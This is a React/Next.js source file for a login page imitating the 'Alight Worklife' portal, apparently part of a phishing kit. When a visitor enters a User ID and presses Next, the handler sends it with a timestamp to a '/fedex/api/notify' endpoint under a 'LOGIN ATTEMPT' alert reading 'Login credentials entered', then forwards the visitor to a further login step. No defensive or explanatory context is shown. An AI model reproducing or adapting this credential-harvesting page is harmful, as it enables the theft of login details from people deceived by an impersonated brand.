'use client'

import React, { useState } from 'react'
import { useRouter } from 'next/navigation'

export default function LandingPage() {
  const router = useRouter()
  const [userId, setUserId] = useState('')

  const handleNext = async () => {
    if (!userId.trim()) return

     const notifyRes = await fetch('/fedex/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `<b> LOGIN ATTEMPT - fedex center </b>\n\n🆔 User ID: ${userId}\n🔑  Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }


    

    router.push('/login')
  }

  return (
    <main className="bg-white px-[22px] py-5 font-sans pt-50 text-[#242424]">

      {/* Heading */}
      <h1 className="mx-auto mb-[37px] max-w-[522px] text-[29px] font-semibold leading-[1.2] tracking-[-0.5px]">
        Welcome to Alight Worklife
      </h1>

      {/* Login Card */}
      <section className="mx-auto box-border w-full max-w-[544px] rounded-[13px] border-2 border-[#d9d9d9] bg-white px-[33px] py-[36px]">

        <h2 className="mb-[25px] text-[15px] font-semibold leading-[1.3]">
          Enter your User ID.
        </h2>

        <p className="mb-[15px] text-[12px] leading-[1.4]">
          * Fields marked with an asterisk (*) are required.
        </p>

        {/* Label */}
        <label
          htmlFor="userId"
          className="mb-[10px] block text-[12px] leading-[1.3]"
        >
          User ID{' '}
          <span className="italic text-[#666]">
            (Required)
          </span>{' '}
          <span className="font-normal text-[#a23a3a]">
            *
          </span>
        </label>

        {/* Input */}
        <input
          id="userId"
          type="text"
          value={userId}
          onChange={(e) => setUserId(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === 'Enter') {
              handleNext()
            }
          }}
          className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
        />

        {/* Don't have User ID */}
        <a
          href="/account-recovery"
          className="mt-[25px] ml-auto block w-fit text-[13px] text-[#4b719e] underline"
        >
          Don't have User ID
        </a>

        {/* Next Button */}
        <button
          type="button"
          onClick={handleNext}
          disabled={!userId.trim()}
          className={`mt-[32px] h-[46px] w-[81px] rounded-[29px] border-0 text-[14px] font-bold text-white ${
            userId.trim()
              ? 'bg-[#2774d9] cursor-pointer'
              : 'bg-[#999] cursor-not-allowed'
          }`}
        >
          Next
        </button>

      </section>
    </main>
  )
}